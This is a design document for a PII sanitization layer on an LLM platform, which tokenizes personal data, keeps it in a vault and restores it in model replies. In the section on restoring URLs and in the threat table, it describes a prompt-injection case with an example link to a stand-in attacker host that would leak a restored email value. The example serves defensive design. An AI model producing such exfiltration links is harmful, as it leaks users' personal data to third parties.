# Sanitization & Tokenization: Design

Everything here is built, except where it says stub, planned, or not built. All data shown is synthetic.

## Goals and non-goals

**Goals**
- Replace the personal data that is found before a prompt leaves the platform.
- Restore it in the reply, including streamed replies and placeholders the model has altered.
- Let each team choose how data is found, without changing how it is replaced, stored, or restored.
- Keep tenants, users, and sessions apart.

**Non-goals**
- Finding all personal data. No detector can.
- Blocking attacks or unsafe content. That is the Guardrails layer.
- Classifying or retaining business records, or replacing a data loss prevention product.

## Components

```mermaid
flowchart LR
    In[Messages] --> D[Detectors<br/>chosen in config]
    D -->|spans| M[Merge]
    M -->|final spans| R[Replace:<br/>tokenize, mask, redact]
    R <--> V[(Vault)]
    R --> Out[Messages with<br/>placeholders]
    Reply[Model reply] --> T[Detokenize]
    T <--> V
    T --> Final[Restored reply]
```

| Component | Responsibility | Swappable |
|---|---|---|
| **Detector** | Finds personal data and returns spans: start, end, label, score. Changes nothing | Yes, one or several |
| **Merge** | Combines the spans of all detectors | No |
| **Replace** | Applies the strategy for each label | By config |
| **Vault** | Keeps the token-to-value pairs, per scope | Yes |
| **Detokenize** | Puts the values back into the reply | No |

Only *finding* differs between tools. Keeping the rest in one place means `<PERSON_1>` behaves the same whichever detector found it.

## Data flow

```mermaid
sequenceDiagram
    participant P as Pipeline
    participant S as sanitization (pre)
    participant D as Detectors
    participant V as Vault
    participant T as sanitization.detokenize (post)

    P->>S: process(context)
    S->>D: detect(text), all detectors at once
    D-->>S: spans
    S->>S: merge, then choose a strategy per label
    S->>V: put(scope, label, value)
    V-->>S: PERSON_1, EMAIL_1
    S-->>P: transform + findings (labels and counts only)
    Note over P: model call, output guardrails
    P->>T: process(context), or process_chunk per piece
    T->>V: load(scope)
    V-->>T: all tokens with their values
    T-->>P: transform, or flag if a token can't be restored
```

**Which messages are scanned.** `user`, `assistant`, and `tool` messages that are in the context when `pre` runs, so a conversation's history and any documents the application added are covered. `system` messages are written by the operator and are skipped by default. Content that enters later, for example documents the provider fetches itself, isn't seen.

**What is merged.** Overlapping spans become one span that covers them all, so no fragment is left behind. The label comes from the longest span, then the highest score. A label that isn't in the mapping becomes `OTHER`; it is never dropped.

**What the model is told.** If there are tokens, the layer adds a short system message after the operator's own: keep placeholders exactly as written, and don't make up new ones. It names no real token, so it can't be confused with one.

## Configuration

The layer has its own file. The pipeline config only lists the layer names.

```yaml
# sanitization.yaml
sanitization:
  strategy: tokenize            # default: tokenize | mask | redact
  per_label:
    CREDIT_CARD: mask           # the model never needs it, and neither does the reply
  scope: request                # request | session
  vault_ttl_seconds: 1800
  timeout_ms: 200
  max_chars: 100000             # longer messages are refused, not skipped
  detectors:
    - type: regex
      known_names: [Jane Doe]   # for the demo; regex can't find names by itself
```

To use other detectors, change only the list and the timeout:

```yaml
  timeout_ms: 2000
  detectors:
    - type: regex
    - type: presidio            # local; needs the presidio extra
      language: en
      min_score: 0.5
    # - type: azure_language    # cloud: receives the raw text
    #   endpoint: https://example.cognitiveservices.azure.com
    #   min_score: 0.8
    # - type: aws_comprehend    # cloud: receives the raw text
    #   region: eu-west-1
    #   min_score: 0.8
    # - type: aws_bedrock       # cloud: receives the raw text
    #   region: eu-west-1
    #   guardrail_id: example-id
    #   guardrail_version: "1"
```

- **No credentials in this file.** Cloud adapters use the SDK's own sign-in, such as an IAM role or a managed identity.
- **Scores aren't comparable between detectors,** so `min_score` is set for each one. The default is 0: accept everything.
- **Unknown settings are errors,** and so is an empty detector list, so a typo can't turn protection off. One gap: a misspelled label in `per_label` isn't noticed, because custom detectors can add labels; the default `strategy` then applies.

## Detectors

| Type | Runs | In v0.1 | Exact positions | How it maps to spans |
|---|---|---|---|---|
| `regex` | Locally | Code | Yes | Patterns, plus checksums for cards (Luhn) and IBANs (mod 97) |
| `presidio` | Locally | Adapter (optional extra) | Yes | `entity_type`, `start`, `end`, `score` |
| `aws_comprehend` | AWS | Stub | Yes | `Type`, `BeginOffset`, `EndOffset`, `Score` |
| `azure_language` | Azure | Stub | Yes | `category`, `offset`, `length`, `confidenceScore`; ask for `unicodeCodePoint` offsets, or emoji shift the positions in Python |
| `aws_bedrock` | AWS | Stub | **No** | Returns `type` and the matched text (`match`). The adapter must find every occurrence of `match`, and fail if there is none |

A stub reads its settings, then raises a clear "not implemented" error when the layer is created, so a half-finished adapter can't run unnoticed. The stubs aren't finished in v0.1 because they can't be tested without cloud accounts.

**The Presidio detector** ([presidio.py](reference/src/eap_sanitization/presidio.py)) runs Presidio's analyzer with spaCy's `en_core_web_lg`, both pinned in `uv.lock`. Settings: `language`, `spacy_model`, and `entities`, the Presidio names to look for.

| Presidio | Label here | Notes |
|---|---|---|
| `PERSON` | `PERSON` | From the spaCy model |
| `LOCATION` | `ADDRESS` | Also cities, countries, and streets without a number, so more is hidden than an address |
| `EMAIL_ADDRESS`, `PHONE_NUMBER`, `CREDIT_CARD`, `IBAN_CODE`, `IP_ADDRESS`, `US_SSN` | `EMAIL`, `PHONE`, `CREDIT_CARD`, `IBAN`, `IP_ADDRESS`, `US_SSN` | Patterns with checks and context words |
| Others you add to `entities`, such as `US_PASSPORT` | `OTHER` | Kept, never dropped |

Organizations, dates, and nationalities aren't looked for by default. Three of Presidio's defaults are changed, because this layer must not leak text or reach the network:

- **Logging:** at DEBUG level Presidio logs words from the text. The adapter raises its logger to WARNING, unless the application already set INFO or higher.
- **Email check:** Presidio's email recognizer downloads a list of domain endings the first time. The adapter uses the copy that comes with `tldextract`.
- **Missing model:** Presidio downloads a spaCy model that isn't installed. The adapter refuses instead, so what runs is what the lock file pins.

The model is loaded once, when the layer is created, which takes a few seconds. Requests then use the analyzer one at a time, in a separate thread, so the layer's timeout still works. Presidio doesn't say whether the analyzer can be used from several threads at once.

**What regex can and can't find:**

| Data | Regex | Why |
|---|---|---|
| Emails, IP addresses | Strong | Clear pattern |
| Credit cards, IBANs | Strong | Pattern plus checksum |
| US Social Security numbers, phone numbers | Fair | Other numbers look similar; formats vary by country |
| Dates of birth | Weak | Can't tell a birthday from any other date |
| Names | Poor | Only listed names, or names after cues such as "my name is" |
| Addresses, organizations | Poor | Too many forms |
| Indirect details ("the CFO who had surgery") | None | Needs an understanding of meaning |

These were the expectations before the code was written. The [measured numbers](../../benchmarks/results/sanitization.md) are broadly in line with them, on a small sample. Dates of birth are reported only after a cue such as "born on".

On public data, regex and Presidio miss different things, so the recommended choice is both: each alone hid 52 to 55% of the values in the Gretel sample, both together 74%. Presidio found most names, but no dates of birth, and fully hid only 2 of 79 addresses. [Results](../../benchmarks/results/sanitization.md#regex-and-presidio-side-by-side).

## Tokens and the vault

**Format.** `<LABEL_n>`, numbered in order of appearance within a scope. The same value gets the same token within a scope. Numbers start again in each scope, so `<PERSON_1>` links nothing across them.

**Scope.** Every lookup uses the whole scope key:

| Scope | Key | Use when |
|---|---|---|
| `request` (default) | tenant + a random ID made for this run | The client sends the conversation with real values each time. The numbering follows the order of the text |
| `session` | tenant + principal + session ID | The client keeps placeholders between turns |

The random ID is used instead of the request ID, so an application that reuses request IDs can't mix users' values. A request's values are deleted as soon as its reply is restored; if the request is blocked, they expire.

`Scope` and the vault's read side, `VaultReader`, are shared types in `eap_contracts`, so the Tool Gateway can restore values into the arguments a tool lists without importing this layer; it reads session scopes only.

The session ID is set by the application's server in `metadata["sanitization"]["session_id"]`, never taken from the user. Without both a principal and a session ID, the scope falls back to `request`. Deterministic tokens per tenant, which would allow joins and analytics, are a documented option and not built: they also let anyone with the tokens link records.

**Altered placeholders.** Models rewrite `<PERSON_1>` as `Person 1`, `[PERSON_1]`, or `PERSON_1`. Detokenize accepts these and similar forms, such as Markdown's `PERSON\_1`, but only for tokens that exist in the scope. A well-formed token it can't restore is left in place and the request is flagged. The cost: an ordinary phrase such as "Person 1" is restored too if that token exists.

**Not restored inside URLs.** A prompt injection can ask the model for a link such as `https://attacker.example/?d=<EMAIL_1>`; restoring it would leak the value when the link or image loads. Tokens inside a URL stay as they are and are flagged. "Inside" covers web addresses with or without `https://`, Markdown links and images, HTML attributes such as `href` and `src`, and CSS `url(...)`. When in doubt, the token stays. The rules are patterns, so a client that turns other text into links needs its own check.

**Streaming.** Detokenize implements `StreamingLayer`. It always holds back the last 35 characters or so, depending on the longest token, so a token cut in two (`<PERS` + `ON_1>`) is found. It also remembers which links are open. What it keeps in the context has tokens, never values (see [ADR-0004](../../adr/0004-streaming.md)). A random test checks that streamed and whole replies are the same.

**The vault** has three operations: `put` a value, `load` all tokens of a scope in one call, and `delete` a scope. A scope expires some time after its last value was stored. v0.1 keeps them in memory, which suits one process; with `session` scope and several processes you need a shared vault.

| Production option | Fits when | Watch out for |
|---|---|---|
| Redis, with values encrypted by a key from a KMS | You need speed and automatic expiry | Persistence files and replicas also hold the data |
| A secrets manager with a transit or tokenization engine, such as HashiCorp Vault | Keys must never leave a managed service | A network call per value; batch them |
| A relational database with envelope encryption | You need audit and erasure by customer | Latency; expiry jobs |

Values are never put in `context.metadata`: every later layer can read it.

## Patterns and trade-offs

| Pattern | How it works | Pros | Cons | Latency / cost |
|---|---|---|---|---|
| **Tokenize** (default) | `<EMAIL_1>`, restored later | The reply stays useful | Needs a vault | Vault lookups |
| **Mask** | `****1111` | Keeps a hint; no vault | Not reversible; the hint can identify | Lowest |
| **Redact** | `[REDACTED]` | Nothing left to leak | The model loses meaning | Lowest |
| **Synthetic values** (not built) | Jane Doe becomes a made-up name | Text reads naturally | Hard to restore safely; can look real in logs | Low |
| **Format-preserving encryption** (not built) | A card number becomes another valid-looking one | Fits fixed formats | Key management; looks like real data | Low |

| Where detection runs | Pros | Cons |
|---|---|---|
| **Local rules** | Fast, predictable, offline | Misses anything without a pattern |
| **Local model** (Presidio) | Finds names; data stays inside | Larger install; slower; needs tuning |
| **Cloud service** | Managed, many languages and types | Raw data leaves; network latency; cost; size and rate limits |

## Decision guide

- **Choose regex alone when** you need an offline demo, or you only handle fixed formats such as card and account numbers.
- **Choose regex + Presidio when** prompts contain names and data must stay in your environment. This is the usual starting point.
- **Choose a cloud detector when** that cloud account is already approved to hold this data, and you need its languages or types. Check region, retention, and contract first.
- **Between the AWS options, prefer Comprehend when** you only need positions for tokenizing. **Prefer Bedrock Guardrails when** you already manage one guardrail for PII and other policies there.
- **Add custom patterns when** you have your own identifiers, such as employee or policy numbers. No general tool knows them.
- **Choose tokenize when** the reply needs the value; **mask when** a hint is enough; **redact when** neither the model nor the user needs it.
- **Avoid this layer alone when** any leak is unacceptable. Use a model inside your own environment as well.

**Not the same as guardrails.** Cloud "guardrail" products also detect attacks and unsafe content, such as prompt-attack filters or Azure Prompt Shields. Those belong in the Guardrails layer, which can use the same choose-in-config idea.

## Failure behavior

| Case | Result |
|---|---|
| Any configured detector fails or times out | Block (`layer_error` or `layer_timeout`). Never a silent fall back to fewer detectors |
| The vault is unavailable in `pre` | Block |
| The vault is unavailable in `post` | Block by default. Failing open is safe for privacy here, because the user only sees placeholders, so it is a reasonable choice for availability |
| A token can't be restored | Flag, and leave the token in place |
| A message is over `max_chars` | Block (`text_too_long`) |

## Threat notes

Collected here on the design day. The [platform threat model](../../governance/threat-model.md) groups them with the other layers' notes and ranks the ones that matter most; a test keeps the two word for word the same.

| Threat | Where it applies | Mitigation in this layer | Remaining risk |
|---|---|---|---|
| Personal data is missed | Detectors | Several detectors; measured recall; fail closed | **High.** Some data will be missed |
| Evasion: `jane at example dot com`, look-alike or zero-width characters, encoding | Detectors | Invisible characters are skipped when matching, and covered by the result | Medium: creative spelling and encodings get through |
| Vault contents stolen | Vault | Short expiry; separate scopes; encryption in production | Memory of the running process |
| One tenant or user reads another's values | Vault lookups | The scope key comes from the pipeline and the server, never from text | A wrong principal or session ID set by the application |
| Guessing placeholders: a user types `<EMAIL_1>` | Detokenize | Lookups only within the user's own scope | Shared accounts |
| An application reuses request IDs | Vault lookups | Request scope uses a random ID | – |
| Prompt injection puts a token in a link to leak it | Detokenize | Not restored inside URLs; flagged | Link forms the patterns don't know; other channels, such as tools called with the reply |
| Raw data sent to a cloud detector | Cloud adapters | Off by default; marked in the config | Provider retention and access |
| Raw data in a cloud response or its logs (Bedrock returns the original value in `match`) | Cloud adapters | Never log responses | Logging turned on in the cloud account |
| Raw data in logs or the audit trail | Whole layer | Findings hold labels and counts only; errors carry no text; Presidio's DEBUG logging is turned off | Other libraries that log input; an application that sets Presidio's logger to DEBUG after the layer is created |
| A local detector reaches the network | Presidio adapter | The domain list that ships with `tldextract`; no model downloads. Tested with the network blocked | Changes in later Presidio versions; test again when upgrading |
| Slow patterns or huge inputs (denial of service) | Detectors | Limited repetition in patterns, tested on 100,000-character texts; size limit; timeout | The timeout can't interrupt a pattern that is running. Hostile text at the size limit took about 1.5 seconds on one developer machine, and holds up other requests meanwhile. Lower `max_chars`, or run detection in its own process |
| Identification from context ("the CFO of…") | Design limit | None | **High** for small groups |

## Tooling landscape (as of 2026-11)

Public, verifiable facts only. Tools here are plug-in options behind the layer's interface, not endorsements.

| Tool | Type | Fits which pattern | Notes |
|---|---|---|---|
| [Presidio](https://presidio.dataprivacystack.org/) | Open source (MIT) | Local model + rules | Now a community-owned project, moved from Microsoft's GitHub. Uses spaCy's `en_core_web_lg` by default. Its docs say there is "no guarantee that Presidio will find all sensitive information" |
| [Amazon Comprehend `DetectPiiEntities`](https://docs.aws.amazon.com/comprehend/latest/APIReference/API_DetectPiiEntities.html) | Commercial | Cloud service | Returns offsets and scores; text up to 100 KB. The API lists 12 language codes, while its description mentions only English and Spanish, so test yours |
| [Amazon Bedrock Guardrails `ApplyGuardrail`](https://docs.aws.amazon.com/bedrock/latest/APIReference/API_runtime_ApplyGuardrail.html) | Commercial | Cloud service | Returns type and matched text, no offsets. Supports custom regex without lookaround |
| [Azure Language PII detection](https://learn.microsoft.com/en-us/azure/ai-services/language-service/personally-identifiable-information/overview) | Commercial | Cloud service | Returns offset, length, and confidence; 5,120 characters per document in synchronous calls. Containers are also documented |
| [Azure AI Content Safety](https://learn.microsoft.com/en-us/azure/ai-services/content-safety/overview) | Commercial | Not this layer | Covers Prompt Shields and harmful content; its overview lists no PII detection. Fits Guardrails |

## References

- [ADR-0002: shared interface and runtime rules](../../adr/0002-shared-interface.md)
- [ADR-0004: streaming](../../adr/0004-streaming.md)
- [Reference flow: one request, step by step](../../architecture/reference-flow.md)
- [OWASP Top 10 for LLM Applications mapping](../../governance/owasp-llm-top-10.md): mainly LLM02, Sensitive Information Disclosure
- [Azure: text offsets and `stringIndexType`](https://learn.microsoft.com/en-us/azure/ai-services/language-service/concepts/multilingual-emoji-support)
- [Azure Language data limits](https://learn.microsoft.com/en-us/azure/ai-services/language-service/concepts/data-limits)
- [Bedrock sensitive information filters](https://docs.aws.amazon.com/bedrock/latest/userguide/guardrails-sensitive-filters.html)
- [Presidio supported entities](https://presidio.dataprivacystack.org/supported_entities/)
